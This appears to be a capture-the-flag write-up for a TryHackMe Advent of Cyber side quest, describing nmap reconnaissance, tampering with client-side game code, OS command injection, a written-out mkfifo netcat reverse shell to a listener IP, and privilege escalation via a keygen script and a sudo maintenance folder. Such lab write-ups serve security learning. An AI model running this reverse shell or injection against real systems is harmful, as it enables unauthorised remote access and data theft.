# SQ1 The Unwinnable Game THM AoC

The first sidequest for AoC 2026 is an unbeatable game that has locked away the towns files behind it.

The first step is to understand what the target is running with an nmap scan

```bash
nmap -sCV -p- <target-ip>
PORT      STATE SERVICE VERSION
22/tcp    open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.5 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 88:f3:2f:30:0e:6e:1f:7e:04:11:d1:3c:ad:99:bb:90 (ECDSA)
|_  256 09:df:1f:a0:b8:df:4d:68:34:d7:84:28:79:07:b6:c2 (ED25519)
31337/tcp open  Elite?
| fingerprint-strings: 
|   GetRequest: 
|     HTTP/1.1 200 OK
|     Server: Werkzeug/3.1.9 Python/3.12.3
|     Date: Sun, 06 Dec 2026 14:53:00 GMT
|     Content-Type: text/html; charset=utf-8
|     Content-Length: 1654
|     Connection: close
|     <!DOCTYPE html>
|     <html lang="en">
|     <head>
|     <meta charset="UTF-8">
|     <title>Cypher Creek Ransom Portal</title>
|     <link rel="stylesheet" href="/static/style.css">
|     </head>
|     <body>
|     <div class="wrap">
|     <h1>
|     Yeti's Ransom Portal 
|     </h1>
|     class="lede">
|     Your files are gone. Every villager's are. But the Bandit Yeti is a
|     showman at heart. Beat his game and your files come back, free.
|     </p>
|     <div class="sheriff">
|     <p><strong>Sheriff Hashley:</strong> "Five years now. I've watched every
|     soul in this town line up for that game. Not one has ever won. Doesn't
|     stop the kids queuing up again the next morning, though. Maybe you'll be
|     one. Maybe you won't. Either way, good luck."</p>
|     </div>
|   SIPOptions: 
|     <!DOCTYPE HTML>
```

Two ports are open SSH and a website on port 31337 (not the default port we expect the website to be on) lets see whats on there.

![](<.gitbook/assets/Pasted image 20261206150157.png>)

We're presented with the game, lets try to beat it. The game seems to be rigged and is unbeatable, if they don't want to play fair lets try to influence the game.

![](<.gitbook/assets/Pasted image 20261206150741.png>)

The games script is client-side in the `game.js` script, this means we can manipulate the code so we can win. Right-click the script then Add override script.

![](<.gitbook/assets/Pasted image 20261206151137.png>)

Here we have changed the score to 100 in the `startGame()` function, lets see if we win.

![](<.gitbook/assets/Pasted image 20261206151507.png>)

We've been redirected to the `/vault` and have achieved our first flag and we have also found a file recovery system. Lets see if its susceptible to injection.

![](<.gitbook/assets/Pasted image 20261206151623.png>)

We've got confirmation of OS injection and we can see the user that is running the website is `relay`, lets have a look where we are and what files we can see.

![](<.gitbook/assets/Pasted image 20261206151742.png>)

We've got a `user.txt` file lets look inside.

![](<.gitbook/assets/Pasted image 20261206151910.png>)

Our second flag from OS injection, let's get a permanent foothold on the server and find out who's behind this game.

![](<.gitbook/assets/Pasted image 20261206152714.png>)

We'll set up our listener to catch the connection and we'll use mkfifo reverse shell `rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.82.114.115 9001 >/tmp/f` through the OS injection.

![](<.gitbook/assets/Pasted image 20261206153650.png>)

We now have a connection to the server with our reverse shell and can start to look through the files on the server with an interactive shell.

![](<.gitbook/assets/Pasted image 20261206154707.png>)

Looking in `/opt/cypher_stream` we can find our next flag. Looking in `keygen.py` it looks like this is generating a new password for the operator account each time it is ran with the salt right there, lets run it and see if we can SSH as the operator.

![](<.gitbook/assets/Pasted image 20261206154857.png>) ![](<.gitbook/assets/Pasted image 20261206154916.png>)

Lets try this password. We don't have the public key lets try switching to the operator instead.

![](<.gitbook/assets/Pasted image 20261206155314.png>)

And we are now the operator allowing us to look in there home directory for the last two flags. We find one in the home directory `operator.txt` ![](<.gitbook/assets/Pasted image 20261206155452.png>)

Reading the README we can run sudo commands by dropping them into the maintenance folder

![](<.gitbook/assets/Pasted image 20261206155633.png>)

![](<.gitbook/assets/Pasted image 20261206160209.png>)

We have confirmed this and can see the root.txt, lets try reading it.

![](<.gitbook/assets/Pasted image 20261206160357.png>)

And now we have the final root flag.

## Conclusion

We ran a nmap scan and discovered a web application with an impossible game. We changed the javascript code which was loaded client-side to let us win. This revealed `/vault` the input field allowed for OS injection, using this we managed to get a reverse shell into the server. We found a python script that allowed a new password to be generated for the operator account elevating our privileges, this account had access to the maintenance folder which allowed for sudo commands to be ran.
